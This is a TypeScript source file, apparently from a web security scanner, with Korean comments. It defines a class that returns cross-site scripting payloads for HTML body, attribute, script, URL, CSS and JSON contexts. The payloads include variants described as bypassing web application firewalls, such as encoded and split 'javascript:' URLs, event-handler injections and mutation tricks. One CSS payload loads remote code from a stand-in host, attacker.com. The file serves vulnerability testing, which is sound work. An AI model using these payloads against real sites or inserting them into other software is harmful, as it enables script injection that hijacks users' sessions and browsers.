import type { ReflectionContext } from './context-identifier';

export class XSSPayloadGenerator {
  /**
   * 컨텍스트별 XSS 페이로드 목록 반환.
   * 실전 벤치마크에서 검증된 페이로드 + WAF 벤더별 우회 변형 포함.
   */
  generate(context: ReflectionContext): string[] {
    switch (context) {
      case 'html_body':
        return [
          '<script>alert(1)</script>',
          '<img src=x onerror=alert(1)>',
          '<input autofocus onfocus=alert(1)>',
          '<svg onload=alert(1)>',
          '<img src=1 onanimationend=alert(1)>',
          '<body onpageshow=alert(1)>',
          '<details open ontoggle=alert(1)>',
          '<video autoplay onloadstart=alert(1) src=x>',
          '<!--<img src="--><img src=x onerror=alert(1)">',
          '<math><mtext></table></math><img src=x onerror=alert(1)>',
        ];
      case 'html_attribute':
        return [
          '" onmouseover="alert(1)',
          "' onmouseover='alert(1)",
          '" autofocus onfocus="alert(1)',
          '" onpointerover="alert(1)',
          '"><script>alert(1)</script>',
          '\'><svg/onload=alert(1)>',
        ];
      case 'script_block':
        return [
          "';alert(1)//",
          '";alert(1)//',
          "\\';alert(1)//",
          '`${alert(1)}`',
          ' alert(1)',
          ' alert(1)',
          '</script><script>alert(1)</script>',
        ];
      case 'url':
        return [
          'javascript:alert(1)',
          'javascript&colon;alert(1)',
          'java\nscript:alert(1)',
          'java\tscript:alert(1)',
          'javascript:alert(1)',
          'data:text/html,<script>alert(1)</script>',
        ];
      case 'css':
        return [
          'expression(alert(1))',
          '-moz-binding:url("http://attacker.com/xss.xml#xss")',
          'background:url("javascript:alert(1)")',
        ];
      case 'json_body':
        return [
          '</script><script>alert(1)</script>',
          '"}<img src=x onerror=alert(1)>',
        ];
      case 'no_reflection':
        return [];
    }
  }
}
